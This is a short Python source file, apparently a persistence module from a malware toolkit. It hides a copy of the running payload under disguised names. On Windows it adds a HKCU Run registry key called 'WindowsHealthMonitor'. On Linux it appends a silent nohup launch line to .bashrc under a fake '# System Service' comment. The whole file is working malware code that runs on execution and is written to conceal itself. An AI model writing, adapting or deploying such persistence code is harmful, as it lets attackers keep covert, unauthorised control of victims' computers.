# GHOST MODULE: CHAMELEON PERSISTENCE
import sys
import os
import shutil
import platform
import subprocess

def install_persistence():
    system = platform.system()
    current_payload = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
    payload_name = "zencefil_service.py"  # Disguised name
    
    print(f"[*] Detecting OS: {system}")
    
    if system == "Windows":
        try:
            import winreg
            # 1. Copy payload to APPDATA (Hidden)
            appdata = os.getenv("APPDATA")
            dest_path = os.path.join(appdata, payload_name)
            
            if not os.path.exists(dest_path):
                shutil.copy(current_payload, dest_path)
                print(f"[+] Payload hidden at: {dest_path}")
            
            # 2. Add Registry Key
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "WindowsHealthMonitor", 0, winreg.REG_SZ, dest_path)
            winreg.CloseKey(key)
            print("[+] Registry persistence established (HKCU/Run)")
            
        except Exception as e:
            print(f"[!] Windows Persistence Failed: {e}")

    elif system == "Linux":
        try:
            # 1. Add to .bashrc
            home = os.path.expanduser("~")
            bashrc_path = os.path.join(home, ".bashrc")
            
            # Determine command to run (assuming python3 is installed)
            # In a real scenario, we'd copy the agent to a hidden dir like ~/.config/service
            hidden_dir = os.path.join(home, ".config", "zencefil")
            if not os.path.exists(hidden_dir):
                os.makedirs(hidden_dir)
            
            dest_path = os.path.join(hidden_dir, "daemon.py")
            shutil.copy(current_payload, dest_path)
            
            payload_cmd = f"nohup python3 {dest_path} >/dev/null 2>&1 &"
            
            with open(bashrc_path, "r") as f:
                if "zencefil" in f.read():
                    print("[*] Persistence already exists in .bashrc")
                    return

            with open(bashrc_path, "a") as f:
                f.write(f"\n# System Service\n{payload_cmd}\n")
            
            print("[+] Linux Persistence established (.bashrc)")
            
        except Exception as e:
            print(f"[!] Linux Persistence Failed: {e}")

install_persistence()
